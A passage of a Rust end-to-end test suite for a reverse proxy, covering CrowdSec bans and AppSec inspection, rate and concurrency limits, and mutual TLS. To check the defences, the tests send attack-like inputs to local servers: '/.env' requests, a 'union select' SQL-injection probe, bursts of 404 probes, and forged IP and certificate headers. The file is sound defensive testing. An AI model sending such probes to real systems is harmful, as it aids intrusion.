                &etc.join("acquis-conduit.yaml"),
                "/etc/crowdsec/acquis.d/conduit.yaml",
            ),
            "-v",
            &mount(
                &etc.join("acquis-appsec.yaml"),
                "/etc/crowdsec/acquis.d/appsec.yaml",
            ),
            "-v",
            &mount(
                &etc.join("rule.yaml"),
                "/etc/crowdsec/appsec-rules/body-marker.yaml",
            ),
            "-v",
            &mount(
                &etc.join("rule-config.yaml"),
                "/etc/crowdsec/appsec-configs/body-marker.yaml",
            ),
            "-v",
            &mount(&parser, "/etc/crowdsec/parsers/s01-parse/conduit-logs.yaml"),
            "-v",
            &scenario("conduit-block-exploits.yaml"),
            "-v",
            &scenario("conduit-unknown-host.yaml"),
            "-p",
            &format!("127.0.0.1:{}:8080", cs.lapi),
            "-p",
            &format!("127.0.0.1:{}:7422", cs.appsec),
            &format!("crowdsecurity/crowdsec:{CROWDSEC_TAG}"),
        ]);
        let lapi = format!(
            "GET /v1/decisions/stream?startup=true HTTP/1.1\r\nHost: lapi\r\nX-Api-Key: {BOUNCER_KEY}\r\nConnection: close\r\n\r\n"
        );
        wait_until("the CrowdSec local API", Duration::from_secs(120), || {
            exchange(cs.lapi, lapi.as_bytes()).is_some_and(|r| r.status == 200)
        });
        let appsec = format!(
            "GET / HTTP/1.1\r\nHost: appsec\r\nX-Crowdsec-Appsec-Ip: 192.0.2.1\r\nX-Crowdsec-Appsec-Uri: /\r\n\
             X-Crowdsec-Appsec-Host: a\r\nX-Crowdsec-Appsec-Verb: GET\r\nX-Crowdsec-Appsec-Api-Key: {BOUNCER_KEY}\r\n\
             User-Agent: probe\r\nX-Crowdsec-Appsec-User-Agent: probe\r\nConnection: close\r\n\r\n"
        );
        wait_until("CrowdSec AppSec", Duration::from_secs(60), || {
            exchange(cs.appsec, appsec.as_bytes()).is_some_and(|r| r.status == 200)
        });
        cs
    }

    fn cscli(&self, args: &[&str]) -> String {
        let mut all = vec!["exec", self.name.as_str(), "cscli"];
        all.extend_from_slice(args);
        docker(&all)
    }
}

impl Drop for CrowdSec {
    fn drop(&mut self) {
        if thread::panicking() {
            let logs = Command::new("docker")
                .args(["logs", "--tail", "40", &self.name])
                .output();
            if let Ok(o) = logs {
                eprintln!(
                    "crowdsec logs:\n{}{}",
                    String::from_utf8_lossy(&o.stdout),
                    String::from_utf8_lossy(&o.stderr)
                );
            }
        }
        let _ = Command::new("docker")
            .args(["rm", "-f", "-v", &self.name])
            .output();
    }
}

#[test]
#[ignore = "needs docker; run with `mise run test-crowdsec`"]
fn crowdsec_bouncer_and_appsec() {
    let dir = test_dir("crowdsec");
    let cs = CrowdSec::start(&dir);
    let (upstream, _) = echo_upstream();
    let (http_port, https_port, admin) = (free_port(), free_port(), free_port());
    let (cert, key) = self_signed(&dir, "app", &["app.cs.test"]);
    std::fs::write(dir.join("bouncer.key"), format!("{BOUNCER_KEY}\n")).unwrap();
    let cfg_path = dir.join("conduit.yaml");
    std::fs::write(
        &cfg_path,
        format!(
            r#"
server:
  threads: 2
  shutdown_grace: 1s
  pid_file: {d}/conduit.pid
  upgrade_sock: {d}/upgrade.sock
listen:
  http: ["127.0.0.1:{http_port}"]
  https: ["127.0.0.1:{https_port}"]
admin:
  listen: "127.0.0.1:{admin}"
tls:
  certs:
    - {{ name: app, cert: {cert}, key: {key} }}
access_log:
  path: {d}/log/access.log
real_ip:
  header: X-Real-IP
  trusted: [127.0.0.1/32]
crowdsec:
  lapi_url: http://127.0.0.1:{lapi}
  api_key_file: {d}/bouncer.key
  update_interval: 1s
  appsec:
    url: http://127.0.0.1:{appsec}
    timeout: 1s
default_site:
  hosts: [unknown.cs.test]
sites:
  - id: app
    hosts: [app.cs.test]
    upstream: http://127.0.0.1:{upstream}
    plugins:
      - crowdsec: {{ appsec: true }}
  - id: plain
    hosts: [plain.cs.test]
    upstream: http://127.0.0.1:{upstream}
    plugins:
      - crowdsec:
  - id: guarded
    hosts: [guarded.cs.test]
    upstream: http://127.0.0.1:{upstream}
    plugins:
      - block_exploits:
"#,
            d = dir.display(),
            lapi = cs.lapi,
            appsec = cs.appsec,
            cert = cert.display(),
            key = key.display(),
        ),
    )
    .unwrap();
    let _proxy = Proxy {
        child: spawn(&cfg_path, &[], "conduit.log"),
        dir: dir.clone(),
    };
    wait_for_port(http_port);
    wait_until("the first decision pull", Duration::from_secs(20), || {
        !status_json(admin)["crowdsec"]["last_pull"].is_null()
    });

    let get = |host: &str, path: &str, ip: &str| {
        http(
            http_port,
            host,
            path,
            &[("X-Real-IP", ip), ("User-Agent", "e2e/1")],
        )
    };
    let post = |path: &str, ip: &str, body: &str| {
        exchange(
            http_port,
            format!(
                "POST {path} HTTP/1.1\r\nHost: app.cs.test\r\nX-Real-IP: {ip}\r\nUser-Agent: e2e/1\r\n\
                 Content-Type: text/plain\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{body}",
                body.len()
            )
            .as_bytes(),
        )
        .unwrap()
    };
    let metrics = || http(admin, "localhost", "/metrics", &[]).body;
    assert_eq!(get("app.cs.test", "/", "198.51.100.10").status, 200);

    // 1. A decision on an address: refused on every crowdsec site within a pull or two.
    let t = Instant::now();
    cs.cscli(&[
        "decisions",
        "add",
        "--ip",
        "198.51.100.10",
        "--duration",
        "1h",
        "--reason",
        "e2e",
    ]);
    wait_until("the ban on 198.51.100.10", Duration::from_secs(10), || {
        get("app.cs.test", "/", "198.51.100.10").status == 403
    });
    eprintln!(
        "crowdsec: ban applied {:.1}s after cscli",
        t.elapsed().as_secs_f64()
    );
    let r = get("plain.cs.test", "/", "198.51.100.10");
    assert_eq!(r.status, 403);
    assert!(r.body.contains("blocked"), "{r:?}");
    assert_eq!(r.header("cache-control"), Some("no-store, no-transform"));
    assert_eq!(get("app.cs.test", "/", "198.51.100.11").status, 200);

    // 2. A range, of a captcha decision (refused too: no captcha support).
    cs.cscli(&[
        "decisions",
        "add",
        "--range",
        "198.51.100.128/25",
        "--duration",
        "1h",
        "--type",
        "captcha",
    ]);
    wait_until("the range decision", Duration::from_secs(10), || {
        get("plain.cs.test", "/", "198.51.100.200").status == 403
    });
    assert_eq!(get("plain.cs.test", "/", "198.51.100.127").status, 200);

    // 3. Deleting the decision lifts it.
    cs.cscli(&["decisions", "delete", "--ip", "198.51.100.10"]);
    wait_until("the lifted ban", Duration::from_secs(10), || {
        get("app.cs.test", "/", "198.51.100.10").status == 200
    });
    assert_eq!(status_json(admin)["crowdsec"]["decisions"], 1);

    // 4. AppSec, only on the site that asks for it.
    assert_eq!(get("app.cs.test", "/.env", "198.51.100.20").status, 403);
    assert_eq!(get("plain.cs.test", "/.env", "198.51.100.20").status, 200);
    let r = post("/login", "198.51.100.20", "user=a&note=CONDUIT-EVIL-MARKER");
    assert_eq!(r.status, 403, "{r:?}");
    // A clean body is inspected, then reaches the upstream whole.
    let r = post("/login", "198.51.100.20", "user=a&note=fine");
    assert_eq!(r.status, 200, "{r:?}");
    assert!(r.body.ends_with("user=a&note=fine"), "{r:?}");
    // The same over HTTP/2, where Pingora replays the body from its own H2 buffer.
    let h2 = |body: &str| {
        let out = Command::new("curl")
            .args([
                "-sk",
                "--http2",
                "-o",
                "-",
                "-w",
                "\n%{http_code} %{http_version}",
            ])
            .args(["--resolve", &format!("app.cs.test:{https_port}:127.0.0.1")])
            .args(["-H", "X-Real-IP: 198.51.100.22", "-H", "User-Agent: e2e/1"])
            .args(["-H", "Content-Type: text/plain", "--data-binary", body])
            .arg(format!("https://app.cs.test:{https_port}/login"))
            .output()
            .expect("curl");
        String::from_utf8_lossy(&out.stdout).into_owned()
    };
    let out = h2("user=b&note=fine-over-h2");
    assert!(out.ends_with("user=b&note=fine-over-h2\n200 2"), "{out}");
    let out = h2("user=b&note=conduit-evil-marker");
    assert!(out.ends_with("\n403 2"), "{out}");
    let m = metrics();
    assert!(metric(&m, "conduit_crowdsec_blocked_total", &["by=\"appsec\""]).unwrap() >= 2.0);
    assert!(metric(&m, "conduit_crowdsec_blocked_total", &["by=\"crowdsec\""]).unwrap() >= 3.0);
    assert!(
        metric(
            &m,
            "conduit_crowdsec_appsec_requests_total",
            &["result=\"allow\""]
        )
        .unwrap()
            >= 1.0
    );

    // 5. CrowdSec paused: AppSec fails open after its timeout, and the decisions held keep
    // applying while the local API is unreachable.
    docker(&["pause", &cs.name]);
    let t = Instant::now();
    assert_eq!(get("app.cs.test", "/.env", "198.51.100.21").status, 200);
    let waited = t.elapsed();
    assert!(
        waited >= Duration::from_millis(900) && waited < Duration::from_secs(5),
        "{waited:?}"
    );
    wait_until("a failed pull", Duration::from_secs(30), || {
        !status_json(admin)["crowdsec"]["last_error"].is_null()
    });
    assert_eq!(get("plain.cs.test", "/", "198.51.100.200").status, 403);
    docker(&["unpause", &cs.name]);
    wait_until("pulls to recover", Duration::from_secs(30), || {
        status_json(admin)["crowdsec"]["last_error"].is_null()
    });
    assert_eq!(get("plain.cs.test", "/", "198.51.100.200").status, 403);
    assert!(
        metric(
            &metrics(),
            "conduit_crowdsec_appsec_requests_total",
            &["result=\"error\""]
        )
        .unwrap()
            >= 1.0
    );

    // 6. The whole loop: probing 404s in conduit's access log, read by CrowdSec through the
    // parser in deploy/crowdsec, become a ban that conduit enforces.
    let prober = "203.0.113.77";
    for i in 0..20 {
        let r = get("unknown.cs.test", &format!("/probe-{i}.php"), prober);
        assert_eq!(r.status, 404);
    }
    let t = Instant::now();
    wait_until(
        "CrowdSec to ban the prober",
        Duration::from_secs(60),
        || get("app.cs.test", "/", prober).status == 403,
    );
    eprintln!(
        "crowdsec: prober banned {:.1}s after its last probe",
        t.elapsed().as_secs_f64()
    );
    let alerts = cs.cscli(&["alerts", "list", "-o", "json"]);
    assert!(alerts.contains("crowdsecurity/http-probing"), "{alerts}");

    // 7. The scenarios in deploy/crowdsec. A client asking again and again for host names
    // no site serves (closed with 444, as default_site.hosts says) is banned...
    let banned = |ip: &str, scenario: &str| {
        let t = Instant::now();
        wait_until(scenario, Duration::from_secs(60), || {
            get("app.cs.test", "/", ip).status == 403
        });
        eprintln!(
            "crowdsec: {scenario} banned {ip} {:.1}s after its last request",
            t.elapsed().as_secs_f64()
        );
        let alerts = cs.cscli(&["alerts", "list", "--ip", ip, "-o", "json"]);
        assert!(alerts.contains(scenario), "{alerts}");
    };
    let unknown = |host: &str, ip: &str| {
        exchange(
            http_port,
            format!(
                "GET / HTTP/1.1\r\nHost: {host}\r\nX-Real-IP: {ip}\r\nUser-Agent: e2e/1\r\nConnection: close\r\n\r\n"
            )
            .as_bytes(),
        )
    };
    // ...but four are not enough, and a name in default_site.hosts never counts.
    for _ in 0..4 {
        assert!(unknown("scan.example.net", "203.0.113.81").is_none());
    }
    for _ in 0..8 {
        assert_eq!(
            unknown("unknown.cs.test", "203.0.113.82").unwrap().status,
            404
        );
    }
    for _ in 0..6 {
        assert!(unknown("203.0.113.1", "203.0.113.80").is_none());
    }
    banned("203.0.113.80", "conduit/unknown-host");
    assert_eq!(get("app.cs.test", "/", "203.0.113.81").status, 200);
    assert_eq!(get("app.cs.test", "/", "203.0.113.82").status, 200);

    // 8. So is a client that block_exploits refuses again and again; four refusals are not
    // enough.
    for i in 0..4 {
        let r = get(
            "guarded.cs.test",
            &format!("/x?id={i}+union+select+1,2"),
            "203.0.113.91",
        );
        assert_eq!(r.status, 403);
    }
    for i in 0..6 {
        let r = get(
            "guarded.cs.test",
            &format!("/x?id={i}+union+select+1,2"),
            "203.0.113.90",
        );
        assert_eq!(r.status, 403);
    }
    banned("203.0.113.90", "conduit/block-exploits");
    assert_eq!(get("app.cs.test", "/", "203.0.113.91").status, 200);

    let log = std::fs::read_to_string(dir.join("log/access.log")).unwrap();
    assert!(log.contains("\"blocked_by\":\"appsec\""));
    assert!(log.contains("\"blocked_by\":\"crowdsec\""));
}

/// An upstream that answers every request after `delay`, to keep requests in flight.
fn slow_upstream(delay: Duration) -> u16 {
    let listener = TcpListener::bind("127.0.0.1:0").unwrap();
    let port = listener.local_addr().unwrap().port();
    thread::spawn(move || {
        for stream in listener.incoming().flatten() {
            thread::spawn(move || {
                let mut reader = BufReader::new(stream.try_clone().unwrap());
                let mut stream = stream;
                loop {
                    let mut line = String::new();
                    loop {
                        line.clear();
                        if reader.read_line(&mut line).unwrap_or(0) == 0 {
                            return;
                        }
                        if line == "\r\n" {
                            break;
                        }
                    }
                    thread::sleep(delay);
                    if stream
                        .write_all(b"HTTP/1.1 200 OK\r\nContent-Length: 5\r\n\r\nslow\n")
                        .is_err()
                    {
                        return;
                    }
                }
            });
        }
    });
    port
}

#[test]
fn rate_and_concurrency_limits() {
    let dir = test_dir("limits");
    let (upstream, _) = echo_upstream();
    let slow = slow_upstream(Duration::from_millis(800));
    let (http_port, admin) = (free_port(), free_port());
    let cfg_path = dir.join("conduit.yaml");
    let config = |extra: &str| {
        format!(
            r#"
server:
  threads: 2
  shutdown_grace: 1s
  pid_file: {d}/conduit.pid
  upgrade_sock: {d}/upgrade.sock
listen:
  http: ["127.0.0.1:{http_port}"]
admin:
  listen: "127.0.0.1:{admin}"
access_log:
  path: {d}/access.log
real_ip:
  header: X-Real-IP
  trusted: [127.0.0.1/32]
tls:
  watch_interval: 1s
sites:
  - id: api
    hosts: [api.limits.test]
    upstream: http://127.0.0.1:{upstream}
    plugins:
      - rate_limit: {{ requests: 5, per: 1m, match: {{ path: {{ prefix: /login }} }} }}
  - id: slow
    hosts: [slow.limits.test]
    upstream: http://127.0.0.1:{slow}
    plugins:
      - concurrency: {{ max: 2 }}
{extra}"#,
            d = dir.display()
        )
    };
    std::fs::write(&cfg_path, config("")).unwrap();
    let proxy = Proxy {
        child: spawn(&cfg_path, &[], "conduit.log"),
        dir: dir.clone(),
    };
    wait_for_port(http_port);
    let get = |host: &str, path: &str, ip: &str| http(http_port, host, path, &[("X-Real-IP", ip)]);

    // rate_limit: 5 a minute on /login per client; other paths and clients are not affected.
    for _ in 0..5 {
        assert_eq!(get("api.limits.test", "/login", "198.51.100.1").status, 200);
    }
    let r = get("api.limits.test", "/login", "198.51.100.1");
    assert_eq!(r.status, 429, "{r:?}");
    assert_eq!(r.header("retry-after"), Some("60"));
    assert_eq!(get("api.limits.test", "/other", "198.51.100.1").status, 200);
    assert_eq!(get("api.limits.test", "/login", "198.51.100.2").status, 200);

    // A reload (here: a new site) keeps the counts.
    std::fs::write(
        &cfg_path,
        config("  - { id: extra, hosts: [extra.limits.test], upstream: \"http://127.0.0.1:1\" }\n"),
    )
    .unwrap();
    signal(proxy.child.id(), "-HUP");
    wait_until("the reload", Duration::from_secs(10), || {
        status_json(admin)["host_names"] == 3
    });
    assert_eq!(get("api.limits.test", "/login", "198.51.100.1").status, 429);

    // concurrency: the third request of one client while two are in flight is refused at
    // once; another client is not affected; once they finish, there is room again.
    let started = Instant::now();
    let inflight: Vec<_> = (0..2)
        .map(|_| {
            thread::spawn(move || {
                http(
                    http_port,
                    "slow.limits.test",
                    "/",
                    &[("X-Real-IP", "198.51.100.7")],
                )
                .status
            })
        })
        .collect();
    thread::sleep(Duration::from_millis(250));
    let r = get("slow.limits.test", "/", "198.51.100.7");
    assert_eq!(r.status, 429, "{r:?}");
    assert!(
        started.elapsed() < Duration::from_millis(700),
        "refused only after {:?}",
        started.elapsed()
    );
    let other = thread::spawn(move || {
        http(
            http_port,
            "slow.limits.test",
            "/",
            &[("X-Real-IP", "198.51.100.8")],
        )
        .status
    });
    for t in inflight {
        assert_eq!(t.join().unwrap(), 200);
    }
    assert_eq!(other.join().unwrap(), 200);
    assert_eq!(get("slow.limits.test", "/", "198.51.100.7").status, 200);

    let m = http(admin, "localhost", "/metrics", &[]).body;
    assert_eq!(
        metric(
            &m,
            "conduit_limit_refused_total",
            &["site=\"api\"", "limit=\"rate_limit\""]
        ),
        Some(2.0)
    );
    assert_eq!(
        metric(
            &m,
            "conduit_limit_refused_total",
            &["site=\"slow\"", "limit=\"concurrency\""]
        ),
        Some(1.0)
    );
    wait_until("the access log", Duration::from_secs(5), || {
        let log = std::fs::read_to_string(dir.join("access.log")).unwrap_or_default();
        log.contains("\"blocked_by\":\"rate_limit\"")
            && log.contains("\"blocked_by\":\"concurrency\"")
    });
}

/// A CA for client certificates.
struct Ca {
    cert: X509,
    key: PKey<Private>,
}

fn ec_key() -> PKey<Private> {
    let group = EcGroup::from_curve_name(Nid::X9_62_PRIME256V1).unwrap();
    PKey::from_ec_key(EcKey::generate(&group).unwrap()).unwrap()
}

fn cert_builder(cn: &str, org: &str, key: &PKey<Private>, valid: (i64, i64)) -> X509Builder {
    let mut name = X509NameBuilder::new().unwrap();
    name.append_entry_by_nid(Nid::ORGANIZATIONNAME, org)
        .unwrap();
    name.append_entry_by_nid(Nid::COMMONNAME, cn).unwrap();
    let name = name.build();
    let mut b = X509Builder::new().unwrap();
    b.set_version(2).unwrap();
    let mut serial = BigNum::new().unwrap();
    serial.rand(64, MsbOption::MAYBE_ZERO, false).unwrap();
    b.set_serial_number(&serial.to_asn1_integer().unwrap())
        .unwrap();
    b.set_subject_name(&name).unwrap();
    b.set_pubkey(key).unwrap();
    let now = std::time::SystemTime::now()
        .duration_since(std::time::UNIX_EPOCH)
        .unwrap()
        .as_secs() as i64;
    b.set_not_before(&Asn1Time::from_unix(now + valid.0 * 86_400).unwrap())
        .unwrap();
    b.set_not_after(&Asn1Time::from_unix(now + valid.1 * 86_400).unwrap())
        .unwrap();
    b
}

impl Ca {
    fn new(cn: &str) -> Ca {
        let key = ec_key();
        let mut b = cert_builder(cn, "Conduit Test", &key, (-1, 30));
        let subject = {
            let mut n = X509NameBuilder::new().unwrap();
            n.append_entry_by_nid(Nid::ORGANIZATIONNAME, "Conduit Test")
                .unwrap();
            n.append_entry_by_nid(Nid::COMMONNAME, cn).unwrap();
            n.build()
        };
        b.set_issuer_name(&subject).unwrap();
        b.append_extension(BasicConstraints::new().critical().ca().build().unwrap())
            .unwrap();
        b.append_extension(
            KeyUsage::new()
                .critical()
                .key_cert_sign()
                .crl_sign()
                .build()
                .unwrap(),
        )
        .unwrap();
        b.sign(&key, MessageDigest::sha256()).unwrap();
        Ca {
            cert: b.build(),
            key,
        }
    }

    /// A certificate naming `sans` (DNS names, or URIs when they contain `://`), for client
    /// authentication or, with `client: false`, server authentication only.
    fn issue_named(&self, cn: &str, sans: &[&str], client: bool) -> (X509, PKey<Private>) {
        let key = ec_key();
        let mut b = cert_builder(cn, "Conduit Test", &key, (-1, 30));
        b.set_issuer_name(self.cert.subject_name()).unwrap();
        let eku = if client {
            ExtendedKeyUsage::new().client_auth().build().unwrap()
        } else {
            ExtendedKeyUsage::new().server_auth().build().unwrap()
        };
        b.append_extension(eku).unwrap();
        if !sans.is_empty() {
            let mut san = SubjectAlternativeName::new();
            for n in sans {
                if n.contains("://") {
                    san.uri(n);
                } else {
                    san.dns(n);
                }
            }
            let ext = san
                .build(&b.x509v3_context(Some(&self.cert), None))
                .unwrap();
            b.append_extension(ext).unwrap();
        }
        b.sign(&self.key, MessageDigest::sha256()).unwrap();
        (b.build(), key)
    }

    /// A client certificate valid from `valid.0` to `valid.1` days from now.
    fn issue(&self, cn: &str, valid: (i64, i64)) -> (X509, PKey<Private>) {
        let key = ec_key();
        let mut b = cert_builder(cn, "Conduit Test", &key, valid);
        b.set_issuer_name(self.cert.subject_name()).unwrap();
        b.append_extension(ExtendedKeyUsage::new().client_auth().build().unwrap())
            .unwrap();
        b.sign(&self.key, MessageDigest::sha256()).unwrap();
        (b.build(), key)
    }
}

struct MtlsReply {
    resp: Resp,
    reused: bool,
    session: SslSession,
}

/// One request over a new TLS connection with SNI `sni`, optionally presenting a client
/// certificate and offering a session to resume.
fn mtls_get(
    port: u16,
    sni: &str,
    host: &str,
    version: SslVersion,
    cert: Option<&(X509, PKey<Private>)>,
    session: Option<&SslSession>,
    extra: &[(&str, &str)],
) -> MtlsReply {
    let mut b = SslConnector::builder(SslMethod::tls()).unwrap();
    b.set_verify(SslVerifyMode::NONE);
    b.set_min_proto_version(Some(version)).unwrap();
    b.set_max_proto_version(Some(version)).unwrap();
    if let Some((c, k)) = cert {
        b.set_certificate(c).unwrap();
        b.set_private_key(k).unwrap();
    }
    let connector = b.build();
    let mut ssl = connector
        .configure()
        .unwrap()
        .verify_hostname(false)
        .into_ssl(sni)
        .unwrap();
    if let Some(s) = session {
        // SAFETY: a client session; OpenSSL only checks it against the protocol version.
        unsafe { ssl.set_session(s).unwrap() };
    }
    let tcp = TcpStream::connect(("127.0.0.1", port)).unwrap();
    tcp.set_read_timeout(Some(Duration::from_secs(10))).unwrap();
    let mut stream = SslStream::new(ssl, tcp).unwrap();
    stream.connect().unwrap();
    stream
        .write_all(request("/", host, extra).as_bytes())
        .unwrap();
    // Read exactly one response, then take the session (a TLS 1.3 ticket has arrived by
    // then): OpenSSL marks a session unusable once the connection ends without close_notify.
    let resp = parse(&read_response(&mut stream));
    let session = stream.ssl().session().unwrap().to_owned();
    let _ = stream.shutdown();
    MtlsReply {
        resp,
        reused: stream.ssl().session_reused(),
        session,
    }
}

/// One HTTP/1.1 response with a Content-Length body.
fn read_response(s: &mut impl Read) -> Vec<u8> {
    let mut out = Vec::new();
    let mut buf = [0u8; 8192];
    loop {
        if let Some(end) = out.windows(4).position(|w| w == b"\r\n\r\n") {
            let len = parse(&out[..end + 4])
                .header("content-length")
                .and_then(|v| v.parse::<usize>().ok())
                .unwrap_or(0);
            if out.len() >= end + 4 + len {
                return out;
            }
        }
        match s.read(&mut buf) {
            Ok(0) | Err(_) => return out,
            Ok(n) => out.extend_from_slice(&buf[..n]),
        }
    }
}

#[test]
fn mutual_tls() {
    let dir = test_dir("mtls");
    let (upstream, _) = echo_upstream();
    let (http_port, https_port, admin) = (free_port(), free_port(), free_port());
    let ca = Ca::new("Client CA");
    let ca2 = Ca::new("Other CA");
    let ca_path = dir.join("ca.pem");
    std::fs::write(&ca_path, ca.cert.to_pem().unwrap()).unwrap();
    std::fs::write(dir.join("ca2.pem"), ca2.cert.to_pem().unwrap()).unwrap();
    let alice = ca.issue("alice", (-1, 30));
    let expired = ca.issue("old", (-30, -1));
    let mallory = ca2.issue("mallory", (-1, 30));
    let (cert, key) = self_signed(&dir, "server", &["*.mtls.test"]);
    let cfg_path = dir.join("conduit.yaml");
    std::fs::write(
        &cfg_path,
        format!(
            r#"
server:
  threads: 2
  shutdown_grace: 1s
  pid_file: {d}/conduit.pid
  upgrade_sock: {d}/upgrade.sock
listen:
  http: ["127.0.0.1:{http_port}"]
  https: ["127.0.0.1:{https_port}"]
admin:
  listen: "127.0.0.1:{admin}"
access_log:
  path: {d}/access.log
real_ip:
  trusted: [127.0.0.1/32]
tls:
  watch_interval: 1s
  certs:
    - {{ name: server, cert: {cert}, key: {key} }}
sites:
  - {{ id: secure, hosts: [secure.mtls.test], upstream: "http://127.0.0.1:{upstream}", mtls: {{ ca: {d}/ca.pem }} }}
  - {{ id: opt, hosts: [opt.mtls.test], upstream: "http://127.0.0.1:{upstream}", mtls: {{ ca: {d}/ca.pem, optional: true }} }}
  - {{ id: other, hosts: [other.mtls.test], upstream: "http://127.0.0.1:{upstream}", mtls: {{ ca: {d}/ca2.pem }} }}
  - {{ id: open, hosts: [open.mtls.test], upstream: "http://127.0.0.1:{upstream}" }}
"#,
            d = dir.display(),
            cert = cert.display(),
            key = key.display(),
        ),
    )
    .unwrap();
    let _proxy = Proxy {
        child: spawn(&cfg_path, &[], "conduit.log"),
        dir: dir.clone(),
    };
    wait_for_port(https_port);
    let v13 = SslVersion::TLS1_3;
    let get = |sni: &str, host: &str, cert| mtls_get(https_port, sni, host, v13, cert, None, &[]);
    let fingerprint: String = alice
        .0
        .digest(MessageDigest::sha256())
        .unwrap()
        .iter()
        .map(|b| format!("{b:02x}"))
        .collect();

    // Required: a certificate from the configured CA, verified; the upstream learns who it
    // is and cannot be told otherwise by the client.
    let r = get("secure.mtls.test", "secure.mtls.test", None).resp;
    assert_eq!(
        (r.status, r.body.as_str()),
        (403, "client certificate required\n")
    );
    let r = mtls_get(
        https_port,
        "secure.mtls.test",
        "secure.mtls.test",
        v13,
        Some(&alice),
        None,
        &[
            ("X-Client-Cert-Subject", "CN=admin"),
            ("X-Client-Verify", "SUCCESS"),
        ],
    )
    .resp;
    assert_eq!(r.status, 200, "{r:?}");
    assert!(
        r.body.contains("x-client-verify: success\r\n"),
        "{}",
        r.body
    );
    assert!(
        r.body
            .contains("x-client-cert-subject: cn=alice,o=conduit test\r\n"),
        "{}",
        r.body
    );
    assert!(
        r.body
            .contains(&format!("x-client-cert-fingerprint: {fingerprint}\r\n")),
        "{}",
        r.body
    );
    assert!(!r.body.contains("cn=admin"), "{}", r.body);
    let r = get("secure.mtls.test", "secure.mtls.test", Some(&mallory)).resp;
    assert_eq!(r.status, 403);
    assert!(
        r.body.starts_with("client certificate refused: unable to "),
        "{}",
        r.body
    );
    let r = get("secure.mtls.test", "secure.mtls.test", Some(&expired)).resp;
    assert_eq!(
        (r.status, r.body.as_str()),
        (403, "client certificate refused: certificate has expired\n")
    );
    assert_eq!(http(http_port, "secure.mtls.test", "/", &[]).status, 403);

    // optional: no certificate passes and says so; a bad one does not.
    let r = get("opt.mtls.test", "opt.mtls.test", None).resp;
    assert_eq!(r.status, 200);
    assert!(r.body.contains("x-client-verify: none\r\n"), "{}", r.body);
    assert!(
        get("opt.mtls.test", "opt.mtls.test", Some(&alice))
            .resp
            .body
            .contains("x-client-verify: success")
    );
    assert_eq!(
        get("opt.mtls.test", "opt.mtls.test", Some(&expired))
            .resp
            .status,
        403
    );

    // Forwarding headers count only on a connection whose certificate verified: one that
    // showed none is refused with the address that connected (behind Cloudflare, a request
    // from another account, which can name any client address).
    let forged = [("X-Real-IP", "203.0.113.9")];
    let r = mtls_get(
        https_port,
        "secure.mtls.test",
        "secure.mtls.test",
        v13,
        None,
        None,
        &forged,
    );
    assert_eq!(r.resp.status, 403);
    let r = mtls_get(
        https_port,
        "secure.mtls.test",
        "secure.mtls.test",
        v13,
        Some(&mallory),
        None,
        &[("X-Real-IP", "203.0.113.10")],
    );
    assert_eq!(r.resp.status, 403);
    let r = mtls_get(
        https_port,
        "secure.mtls.test",
        "secure.mtls.test",
        v13,
        Some(&alice),
        None,
        &[("X-Real-IP", "203.0.113.11")],
    );
    assert!(
        r.resp.body.contains("x-real-ip: 203.0.113.11\r\n"),
        "{:?}",
        r.resp
    );
    let r = mtls_get(
        https_port,
        "opt.mtls.test",
        "opt.mtls.test",
        v13,
        None,
        None,
        &[("X-Real-IP", "203.0.113.12")],
    );
    assert!(
        r.resp.body.contains("x-real-ip: 203.0.113.12\r\n"),
        "{:?}",
        r.resp
    );
    let clients = || -> Vec<(String, u64)> {
        std::fs::read_to_string(dir.join("access.log"))
            .unwrap_or_default()
            .lines()
            .filter_map(|l| serde_json::from_str::<serde_json::Value>(l).ok())
            .map(|v| {
                (
                    v["client"].as_str().unwrap_or("").to_string(),
                    v["status"].as_u64().unwrap_or(0),
                )
            })
            .collect()
    };
    wait_until("the access log", Duration::from_secs(5), || {
        clients().iter().any(|(c, _)| c == "203.0.113.12")
    });
    let clients = clients();
    assert!(
        clients.contains(&("203.0.113.11".into(), 200)),
        "{clients:?}"
    );
    assert!(
        !clients
            .iter()
            .any(|(c, _)| c == "203.0.113.9" || c == "203.0.113.10"),
        "{clients:?}"
    );

    // A connection set up for another host does not carry over, unless the CAs are the same.
    assert_eq!(
        get("open.mtls.test", "secure.mtls.test", Some(&alice))
            .resp
            .status,
        421
    );
    assert_eq!(
        get("secure.mtls.test", "other.mtls.test", Some(&alice))
            .resp
            .status,
        421
    );
    let r = get("secure.mtls.test", "opt.mtls.test", Some(&alice)).resp;
    assert!(r.body.contains("x-client-verify: success"), "{r:?}");
    assert_eq!(
        get("other.mtls.test", "other.mtls.test", Some(&mallory))
            .resp
            .status,
        200
    );
    assert_eq!(
        get("open.mtls.test", "open.mtls.test", None).resp.status,
        200
    );

    // HTTP/2 carries the connection's certificate to every stream.
    let alice_pem = dir.join("alice.pem");
    let mut pem = alice.0.to_pem().unwrap();
    pem.extend(alice.1.private_key_to_pem_pkcs8().unwrap());
    std::fs::write(&alice_pem, pem).unwrap();
    let out = Command::new("curl")
        .args([
            "-sk",
            "--http2",
            "-w",
            "\n%{http_code} %{http_version}",
            "--cert",
        ])
        .arg(&alice_pem)
        .arg("--resolve")
        .arg(format!("secure.mtls.test:{https_port}:127.0.0.1"))
        .arg(format!("https://secure.mtls.test:{https_port}/"))
        .output()
        .unwrap();
    let out = String::from_utf8_lossy(&out.stdout);
    assert!(out.ends_with("\n200 2"), "{out}");
    assert!(
        out.contains("x-client-cert-subject: cn=alice,o=conduit test"),
        "{out}"
    );

    // Sessions resume only under the CAs they were verified with, on TLS 1.2 and 1.3.
    for version in [SslVersion::TLS1_2, SslVersion::TLS1_3] {
        let get =
            |sni: &str, cert, session| mtls_get(https_port, sni, sni, version, cert, session, &[]);
        // Baseline: a site without mtls resumes its own sessions.
        let open = get("open.mtls.test", None, None);
        let r = get("open.mtls.test", None, Some(&open.session));
        assert!(r.reused, "{version:?}: no resumption at all");
        let first = get("secure.mtls.test", Some(&alice), None);
        assert!(!first.reused);
        // Same site: resumed, and the certificate comes from the session.
        let again = get("secure.mtls.test", None, Some(&first.session));
        assert!(again.reused, "{version:?}: session not resumed");
        assert!(
            again.resp.body.contains("x-client-cert-subject: cn=alice"),
            "{version:?} {:?}",
            again.resp
        );
        // A session from a site without mtls is not resumed here: no certificate, no entry.
        let r = get("secure.mtls.test", None, Some(&open.session));
        assert!(
            !r.reused,
            "{version:?}: open session resumed on an mtls site"
        );
        assert_eq!(r.resp.status, 403);
        // Nor a session verified against other CAs.
        let r = get("other.mtls.test", None, Some(&first.session));
